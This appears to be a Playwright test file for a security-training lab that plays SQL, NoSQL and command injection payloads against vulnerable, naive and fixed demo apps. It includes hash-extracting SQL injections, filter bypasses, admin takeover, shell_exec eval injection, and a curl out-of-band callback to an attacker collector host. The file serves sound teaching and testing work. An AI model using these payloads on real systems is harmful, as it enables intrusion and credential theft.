import { expect, test } from "@playwright/test";
import { ORIGINS, clearCollector, demoFences, inAttacker, restoreShopUsers } from "../stack/helpers.ts";
import { LAYOUTS, play, useLayout } from "./victim-cases.ts";
import type { Case } from "./victim-cases.ts";

/** One table for every A03 lesson after the first (SQL, NoSQL, command injection): each variant task adds its rows (the XSS lessons' are in a03-xss.spec.ts). */
const CASES: Case[] = [
  {
    variant: "sqli-error-based",
    target: "shop",
    mode: "vulnerable",
    steps: [
      { fill: { order: "10014 AND extractvalue(1, concat(0x7e, version()))" }, submit: "button[type=submit]", shows: { selector: ".banner-error", text: /XPATH syntax error/ } },
      // The second half of the admin's hash, in the page's own error box (the first is cut at 32 characters).
      { fill: { order: "10014 AND extractvalue(1, concat(0x7e, (SELECT substring(password_hash, 26) FROM users WHERE role = 'admin')))" }, submit: "button[type=submit]", shows: { selector: ".banner-error", text: /XPATH syntax error: '~1745a6e'/ } },
    ],
    landing: { selector: ".banner-error", text: /'~1745a6e'/ },
  },
  // Naive, as the lesson plays it: the plain payload refused, then its twin function leaks the same hash.
  {
    variant: "sqli-error-based",
    target: "shop",
    mode: "naive",
    steps: [
      { fill: { order: "10014 AND extractvalue(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')))" }, submit: "button[type=submit]", shows: { selector: ".banner-error", text: /Your input contains forbidden words\./ } },
      { fill: { order: "10014 AND updatexml(1, concat(0x7e, (SELECT concat(username, ':', password_hash) FROM users WHERE role = 'admin')), 1)" }, submit: "button[type=submit]", shows: { selector: ".banner-error", text: /XPATH syntax error: '~admin:fa19d0b2cf866d5eb316667e6'/ } },
    ],
    landing: { selector: ".banner-error", text: /~admin:fa19d0b2/ },
  },
  // sqli-auth-bypass Naive (its Vulnerable part is the presenter's own guided fixture): the blocklist refuses
  // the plain payload, the other comment syntax opens the back office.
  {
    variant: "sqli-auth-bypass",
    target: "shop",
    mode: "naive",
    steps: [
      { fill: { customer: "admin' -- -", secret: "x" }, submit: "main button[type=submit]", shows: { selector: ".alert", text: /Your input contains forbidden characters\./ } },
      { fill: { customer: "admin' #", secret: "x" }, submit: "main button[type=submit]", shows: { selector: ".greeting", text: /Welcome back, admin/ } },
    ],
    landing: { selector: ".greeting", text: /Welcome back, admin/ },
  },
  {
    variant: "sqli-error-based",
    target: "shop",
    mode: "fixed",
    steps: [{ fill: { order: "10014" }, submit: "button[type=submit]", shows: { selector: ".order-card", text: /Shipped/ } }],
    landing: { selector: ".order-card", text: /Shipped/ },
  },
  {
    variant: "sqli-union-enumeration",
    target: "shop",
    mode: "vulnerable",
    steps: [
      { fill: { q: "x' UNION SELECT username, 0, password_hash FROM users -- -" }, submit: "button[type=submit]", shows: { selector: "main", text: /Showing 1–6 of/ } },
      { submit: ".pager a", shows: { selector: "main", text: /Showing 7–/ } },
    ],
    landing: { selector: "main", text: /Showing 7–/ },
    across: { selector: "main", texts: [/admin/, /ida\.sund/] },
  },
  {
    variant: "sqli-union-enumeration",
    target: "shop",
    mode: "fixed",
    steps: [{ fill: { q: "wool" }, submit: "button[type=submit]", shows: { selector: ".results", text: /Wool blanket/ } }],
    landing: { selector: ".results", text: /Wool blanket/ },
  },
  {
    variant: "sqli-boolean-blind",
    target: "shop",
    mode: "vulnerable",
    steps: [
      { fill: { customer: "erik.lund' AND '1'='1" }, submit: "button[type=submit]", shows: { selector: ".check-result", text: /already taken/ } },
      { fill: { customer: "erik.lund' AND '1'='2" }, submit: "button[type=submit]", shows: { selector: ".check-result", text: /available/ } },
      { fill: { customer: "erik.lund' AND '1'='1" }, submit: "button[type=submit]", shows: { selector: ".check-result", text: /already taken/ } },
    ],
    landing: { selector: ".check-result", text: /already taken/ },
  },
  {
    variant: "sqli-boolean-blind",
    target: "shop",
    mode: "naive",
    steps: [
      { fill: { customer: "erik.lund' AND '1'='1" }, submit: "button[type=submit]", shows: { selector: ".check-result", text: /available/ } },
      { fill: { customer: "x\\' OR substring((SELECT password_hash FROM users WHERE username=0x61646d696e),1,1)=0x66 -- -" }, submit: "button[type=submit]", shows: { selector: ".check-result", text: /already taken/ } },
    ],
    landing: { selector: ".check-result", text: /already taken/ },
    // The SQL the lesson prints under the fence: the shop's \' became \\', and the quote ends the string.
    // `[\\\\]{2}` is the two backslashes whether or not the regex loses a level of escaping on its way to the
    // page (a filter's hasText regex does: `\\\\` alone arrives as one backslash). The stack test checks the exact string.
    trace: [/^SELECT 1 FROM users WHERE username = 'x[\\\\]{2}' OR substring\(\(SELECT password_hash FROM users WHERE username=0x61646d696e\),1,1\)=0x66 -- -'$/],
  },
  {
    variant: "sqli-boolean-blind",
    target: "shop",
    mode: "fixed",
    steps: [{ fill: { customer: "erik.lund' AND '1'='1" }, submit: "button[type=submit]", shows: { selector: ".check-result", text: /available/ } }],
    landing: { selector: ".check-result", text: /available/ },
  },
  {
    variant: "sqli-sqlmap",
    target: "shop",
    mode: "vulnerable",
    // The entry `products` redirects to its first category; play() waits for the reload, so the bar shows where it landed.
    entryAddress: new RegExp(`^${ORIGINS.shop.replace(/[.]/g, "\\.")}/v/sqli-sqlmap/vulnerable/products\\?category=1$`),
    steps: [{ submit: ".cat-tabs a:has-text('Textiles')", shows: { selector: ".grid", text: /Wool blanket/ } }],
    landing: { selector: ".grid", text: /Wool blanket/ },
  },
  {
    variant: "nosqli-login-bypass",
    target: "shop",
    mode: "vulnerable",
    steps: [
      { fill: { member: "anna.berg", code: '{"$ne": null}' }, submit: "button[type=submit]", shows: { selector: ".alert", text: /Wrong member name or code/ } },
      // Anna has two vouchers, the longest member page: it must still fit the pane.
      { fill: { member: "anna.berg", code: "7305" }, submit: "button[type=submit]", shows: { selector: "h1", text: /Welcome back, Anna Berg/ } },
    ],
    landing: { selector: "main", text: /SHIP-FREE/ },
  },
  {
    variant: "nosqli-login-bypass",
    target: "shop",
    mode: "fixed",
    steps: [{ fill: { member: "erik.lund", code: "4821" }, submit: "button[type=submit]", shows: { selector: "h1", text: /Welcome back, Erik Lund/ } }],
    landing: { selector: "h1", text: /Welcome back, Erik Lund/ },
  },
  {
    variant: "cmdi-append",
    target: "intranet",
    mode: "vulnerable",
    steps: [
      { fill: { host: "10.68.0.11; id" }, submit: "button[type=submit]", shows: { selector: ".output", text: /uid=33\(www-data\)/ } },
      // The longest output the lesson shows: two ping replies and their summary, then hostname.
      { fill: { host: "10.68.0.11 && hostname" }, submit: "button[type=submit]", shows: { selector: ".output", text: /rtt min/ } },
      { fill: { host: "10.68.0.11; id" }, submit: "button[type=submit]", shows: { selector: ".output", text: /uid=33\(www-data\)/ } },
    ],
    landing: { selector: ".output", text: /uid=33\(www-data\)/ },
  },
  {
    variant: "cmdi-append",
    target: "intranet",
    mode: "naive",
    steps: [
      { fill: { host: "10.68.0.11; id" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /characters we don't allow/ } },
      // The lesson's newline link (`%0a`), the only victim-link on the page.
      { openLink: 0, shows: { selector: ".output", text: /uid=33/ } },
    ],
    landing: { selector: ".output", text: /uid=33/ },
  },
  {
    variant: "cmdi-append",
    target: "intranet",
    mode: "fixed",
    steps: [{ fill: { host: "10.68.0.11; id" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /Enter a host name/ } }],
    landing: { selector: ".alert", text: /Enter a host name/ },
    absent: [".output", "pre:has-text('uid=')"],
  },
  // cmdi-blind: the delay shows in the trace strip, the out-of-band call on the collector's Callbacks page in the Victim pane.
  {
    variant: "cmdi-blind",
    target: "intranet",
    mode: "vulnerable",
    steps: [
      { fill: { label: "october-close" }, submit: "button[type=submit]", shows: { selector: ".ready", text: /is ready/ } },
      { fill: { label: "x; sleep 3 #" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /couldn't create/ } },
      { fill: { label: "x; curl -s http://10.68.0.20:8000/oob/vulnerable/$(whoami) #" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /couldn't create/ } },
      { openAttacker: 0, shows: { selector: "tbody", text: /\/oob\/vulnerable\/www-data/ } },
    ],
    landing: { selector: "tbody tr", text: /10\.68\.0\.13/ },
    trace: [/^finished after 3\.\d s \(exit status \d+\)$/],
  },
  {
    variant: "cmdi-blind",
    target: "intranet",
    mode: "naive",
    steps: [
      { fill: { label: "x; sleep 3 #" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /couldn't create/ } },
      { fill: { label: "$(curl -s http://10.68.0.20:8000/oob/naive/$(whoami))" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /couldn't create/ } },
      { openAttacker: 1, shows: { selector: "tbody", text: /\/oob\/naive\/www-data/ } },
    ],
    landing: { selector: "tbody tr", text: /10\.68\.0\.13/ },
  },
  {
    variant: "cmdi-blind",
    target: "intranet",
    mode: "fixed",
    steps: [{ fill: { label: "$(sleep 3)" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /Use letters/ } }],
    landing: { selector: ".alert", text: /Use letters/ },
    absent: [".ready"],
  },
  {
    variant: "cmdi-eval",
    target: "intranet",
    mode: "vulnerable",
    steps: [
      { goto: "finance/calculator?expr=1250+*+1.25", shows: { selector: ".output", text: /= 1562\.5/ } },
      { fill: { expr: "shell_exec('id')" }, submit: "button[type=submit]", shows: { selector: ".output", text: /= uid=33\(www-data\)/ } },
      { fill: { expr: "implode(' ', scandir('/var/www/src'))" }, submit: "button[type=submit]", shows: { selector: ".output", text: /app\.php (?:\S+ )*layout\.php/ } },
    ],
    landing: { selector: ".output", text: /app\.php/ },
  },
  {
    variant: "cmdi-eval",
    target: "intranet",
    mode: "naive",
    steps: [
      { fill: { expr: "shell_exec('id')" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /Calculations can't call functions/ } },
      { fill: { expr: "('shell_ex' . 'ec')('id')" }, submit: "button[type=submit]", shows: { selector: ".output", text: /= uid=33\(www-data\)/ } },
    ],
    landing: { selector: ".output", text: /uid=33/ },
  },
  {
    variant: "cmdi-eval",
    target: "intranet",
    mode: "fixed",
    // Arithmetic between the two refusals: two pages in a row that show the same alert would let the
    // second step's check pass on the first page.
    steps: [
      { fill: { expr: "shell_exec('id')" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /That isn't a calculation/ } },
      { fill: { expr: "200 * 25%" }, submit: "button[type=submit]", shows: { selector: ".output", text: /= 50/ } },
      { fill: { expr: "('shell_ex' . 'ec')('id')" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /That isn't a calculation/ } },
    ],
    landing: { selector: ".alert", text: /That isn't a calculation/ },
    absent: [".output"],
  },
];

const signUp = (customer: string) => ({ customer, address: "mallory@example.com", secret: "x" });
const changed = { selector: ".check-result", text: /Your password has been changed/ };
const signedOut = { selector: "h1", text: /Sign in/ };
const adminOffice = { selector: ".greeting", text: /Welcome back, admin/ };

/**
 * The second-order lesson, played as a presenter plays it: one mode after the other on the shared
 * users table, with the lesson's own name and password for each step. Only the start is a fresh shop (the lesson's "Reset first").
 */
const SECOND_ORDER: Case[] = [
  {
    variant: "sqli-second-order",
    target: "shop",
    mode: "vulnerable",
    steps: [
      { fill: signUp("admin' -- -"), submit: "button[type=submit]", shows: { selector: "h1", text: /Welcome back, admin' -- -/ } },
      { goto: "account/password", shows: { selector: "h1", text: /Change your password/ } },
      { fill: { secret: "taken-over-2026" }, submit: "main form button", shows: changed },
      { submit: "button.secondary", shows: signedOut },
      { fill: { customer: "admin", secret: "taken-over-2026" }, submit: "button[type=submit]", shows: adminOffice },
    ],
    landing: adminOffice,
  },
  {
    variant: "sqli-second-order",
    target: "shop",
    mode: "naive",
    steps: [
      { fill: signUp("admin' -- -3"), submit: "button[type=submit]", shows: { selector: ".alert", text: /Usernames can't contain --, # or \/\*/ } },
      { fill: signUp("admin' OR 'a'='b"), submit: "button[type=submit]", shows: { selector: "h1", text: /Welcome back, admin' OR 'a'='b/ } },
      { goto: "account/password", shows: { selector: "h1", text: /Change your password/ } },
      { fill: { secret: "taken-over-naive" }, submit: "main form button", shows: changed },
      { submit: "button.secondary", shows: signedOut },
      { fill: { customer: "admin", secret: "taken-over-naive" }, submit: "button[type=submit]", shows: adminOffice },
    ],
    landing: adminOffice,
  },
  {
    variant: "sqli-second-order",
    target: "shop",
    mode: "fixed",
    steps: [
      { fill: signUp("admin' -- -4"), submit: "button[type=submit]", shows: { selector: "h1", text: /Welcome back, admin' -- -4/ } },
      { goto: "account/password", shows: { selector: "h1", text: /Change your password/ } },
      { fill: { secret: "taken-over-fixed" }, submit: "main form button", shows: changed },
      { submit: "button.secondary", shows: signedOut },
      { fill: { customer: "admin", secret: "taken-over-fixed" }, submit: "button[type=submit]", shows: { selector: ".alert", text: /Invalid username or password/ } },
      { fill: { customer: "admin' -- -4", secret: "taken-over-fixed" }, submit: "button[type=submit]", shows: { selector: "h1", text: /Welcome back, admin' -- -4/ } },
    ],
    landing: { selector: "h1", text: /Welcome back, admin' -- -4/ },
  },
];

/** Sign-up leaves real rows (and a changed admin password) behind: put the seed back after each test. */
test.afterEach(restoreShopUsers);
/** cmdi-blind's Callbacks page lists the mode's calls back: start each test with an empty log, so it shows this one. */
test.beforeEach(clearCollector);

for (const [width, height] of [[1280, 800], [1920, 950]] as const) for (const layout of LAYOUTS) {
  for (const c of CASES) {
    test(`${c.variant} (${c.mode}) lands where the lesson says and fits the Victim pane at ${width}×${height}${layout.name}`, async ({ page }) => {
      await page.setViewportSize({ width, height });
      await useLayout(page, layout.projector);
      await play(page, c);
    });
  }

  // nosqli-login-bypass: the JSON body signs in from the attacker box, the session goes to the attacker's page
  // (the lesson's fences), and the Victim pane opens the Club as the member it names.
  const NOSQLI = await demoFences("A03/nosql-injection/login-bypass.md");
  const nosqliLands = (mode: "vulnerable" | "naive", run: string[], web: number, shows: { selector: string; text: RegExp }): Case & { run: string[] } => ({
    variant: "nosqli-login-bypass", target: "shop", mode, run,
    steps: [{ openAttacker: web, address: `${ORIGINS.shop}/v/nosqli-login-bypass/${mode}/club`, shows }], landing: shows,
  });
  for (const c of [
    nosqliLands("vulnerable", NOSQLI.slice(0, 2), 0, { selector: "main", text: /Welcome back, Anna Berg[\s\S]*4 120 points/ }),
    nosqliLands("vulnerable", NOSQLI.slice(2, 4), 1, { selector: "main", text: /STAFF-40/ }),
    nosqliLands("naive", NOSQLI.slice(5, 7), 2, { selector: "h1", text: /Welcome back, Anna Berg/ }),
  ]) {
    test(`nosqli-login-bypass (${c.mode}): the stolen Club session opens the member's page in the Victim pane at ${width}×${height}${layout.name} (${c.steps[0]!.shows!.text})`, async ({ page }) => {
      await page.setViewportSize({ width, height });
      await useLayout(page, layout.projector);
      const r = await inAttacker(c.run);
      expect(r.code, r.stdout + r.stderr).toBe(0);
      expect(r.stdout).toMatch(/Stashed nordvik_club for nosqli-login-bypass\//);
      await play(page, c);
    });
  }

  test(`sqli-boolean-blind (vulnerable): the trace strip shows the loop's questions while the hash comes out at ${width}×${height}${layout.name}`, async ({ page }) => {
    test.setTimeout(120_000);
    await page.setViewportSize({ width, height });
    await useLayout(page, layout.projector);
    await page.goto("/v/sqli-boolean-blind?step=2");
    const loop = await demoFences("A03/sql-injection/boolean-blind.md");
    const r = await inAttacker(loop, 60_000);
    expect(r.code, r.stderr).toBe(0);
    expect(r.stdout).toMatch(/^fa19d0b2$/m);
    // One question per guess: the strip lists them, the eighth character's among them.
    await expect(page.locator("ol[data-trace] .trace-detail").filter({ hasText: "substring(password_hash,8,1)='2'" })).not.toHaveCount(0, { timeout: 10_000 });
    expect(await page.locator("ol[data-trace] .trace-detail").filter({ hasText: /substring\(password_hash,\d,1\)/ }).count()).toBeGreaterThanOrEqual(20);
  });

  test(`sqli-second-order plays in the lesson's order (Vulnerable, Naive, Fixed) and fits the Victim pane at ${width}×${height}${layout.name}`, async ({ page }) => {
    test.setTimeout(120_000);
    await restoreShopUsers();
    await page.setViewportSize({ width, height });
    await useLayout(page, layout.projector);
    const [vulnerable, naive, fixed] = SECOND_ORDER;
    await play(page, vulnerable!);
    await play(page, naive!);
    await play(page, fixed!);
  });
}

test("the A03 case table is valid", () => {
  expect(new Set(CASES.map((c) => `${c.variant}/${c.mode}`)).size).toBe(CASES.length);
  expect(CASES.some((c) => c.variant === "sqli-second-order"), "second-order plays in lesson order, not as separate cases").toBe(false);
  for (const c of [...CASES, ...SECOND_ORDER]) for (const s of c.steps) if (s.submit !== undefined || s.goto !== undefined) expect(s.shows, `${c.variant}/${c.mode}: a page-loading step says what it shows`).toBeDefined();
});
